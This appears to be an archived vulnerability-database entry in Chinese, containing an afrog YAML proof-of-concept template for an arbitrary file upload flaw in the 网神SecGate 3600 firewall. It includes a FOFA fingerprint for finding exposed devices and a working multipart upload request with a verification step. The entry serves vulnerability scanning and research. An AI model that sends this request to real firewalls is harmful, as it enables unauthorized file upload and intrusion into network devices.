---
title: 'secworld-secgate3600-obj-av-import-save-fileupload: 网神SecGate 3600 防火墙obj_av_import_save任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 网神SecGate 3600 防火墙
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/secworld-secgate3600-obj-av-import-save-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/rgAZBL7ccGew1cie4vKrkmpe8TkuoCCnz4NjJdnDVKa8oHI2L5amM2KWMyHjGhbC2VwufaeRW2GZidwh2sGvlD3unP07B83QiGAEUa16ysraPGuY9JTurzGhiTo6H4hfBEPlDS7p00EwHpyo-PJGS5KXmyZv8PP25CcI7ZUwDW3TeyJe6NaHKZbABVA
references:
- https://github.com/zan8in/pocwiki/blob/main/%E7%BD%91%E7%A5%9E%E9%98%B2%E7%81%AB%E5%A2%99_app_av_import_save%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-5835.html
- https://huaweicloud.csdn.net/64f97f2587b26b6585a1e7d8.html
- https://www.cnblogs.com/pursue-security/p/17664417.html
- https://blog.csdn.net/qq_39342001/article/details/136778933
- https://github.com/ibaiw/2023Hvv/blob/main/%E7%BD%91%E7%A5%9E%20SecGate%203600%20%E9%98%B2%E7%81%AB%E5%A2%99%20obj_app_upfile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://qkl.seebug.org/category/upload-files
- https://avd.aliyun.com/detail?id=AVD-2023-1700336
- https://cn-sec.com/archives/2070454.html
- https://pentest-tools.com/vulnerabilities-exploits/secgate-3600-firewall-obj-app-upfile-arbitrary-file-upload_28989
---

# secworld-secgate3600-obj-av-import-save-fileupload: 网神SecGate 3600 防火墙obj_av_import_save任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rgAZBL7ccGew1cie4vKrkmpe8TkuoCCnz4NjJdnDVKa8oHI2L5amM2KWMyHjGhbC2VwufaeRW2GZidwh2sGvlD3unP07B83QiGAEUa16ysraPGuY9JTurzGhiTo6H4hfBEPlDS7p00EwHpyo-PJGS5KXmyZv8PP25CcI7ZUwDW3TeyJe6NaHKZbABVA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：网神SecGate 3600 防火墙
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FOFA: fid="1Lh1LHi6yfkhiO83I59AYg=="

## PoC

```yaml
id: secworld-secgate3600-obj-av-import-save-fileupload

info:
  name: 网神SecGate 3600 防火墙obj_av_import_save任意文件上传漏洞
  author: Observer
  severity: critical
  verified: true
  description: |
    FOFA: fid="1Lh1LHi6yfkhiO83I59AYg=="
  tags: secworld,fileupload
  created: 2023/12/07

set:
  randstr: randomLowercase(8)
  randbody: randomLowercase(32)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /?g=app_av_import_save
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"MAX_FILE_SIZE\"\r\n\
        \r\n\
        10000000\r\n\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"upfile\"; filename=\"{{randstr}}.txt\"\r\n\
        Content-Type: text/plain\r\n\
        \r\n\
        {{randbody}}\r\n\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"submit_post\"\r\n\
        \r\n\
        obj_app_upfile\r\n\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"__hash__\"\r\n\
        \r\n\
        0b9d6b1ab7479ab69d9f71b05e0e9445\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 302 
  r1:
    request:
      method: GET
      path: /attachements/{{randstr}}.txt
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_secworld-secgate3600-obj-av-import-save-fileupload-网神secgate-3600-防火墙obj-av-import-save任意文.yaml`](../../pocs/2025/2025_secworld-secgate3600-obj-av-import-save-fileupload-网神secgate-3600-防火墙obj-av-import-save任意文.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/secworld-secgate3600-obj-av-import-save-fileupload.yaml
- https://github.com/zan8in/pocwiki/blob/main/%E7%BD%91%E7%A5%9E%E9%98%B2%E7%81%AB%E5%A2%99_app_av_import_save%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-5835.html
- https://huaweicloud.csdn.net/64f97f2587b26b6585a1e7d8.html
- https://www.cnblogs.com/pursue-security/p/17664417.html
- https://blog.csdn.net/qq_39342001/article/details/136778933
- https://github.com/ibaiw/2023Hvv/blob/main/%E7%BD%91%E7%A5%9E%20SecGate%203600%20%E9%98%B2%E7%81%AB%E5%A2%99%20obj_app_upfile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://qkl.seebug.org/category/upload-files
- https://avd.aliyun.com/detail?id=AVD-2023-1700336
- https://cn-sec.com/archives/2070454.html
- https://pentest-tools.com/vulnerabilities-exploits/secgate-3600-firewall-obj-app-upfile-arbitrary-file-upload_28989
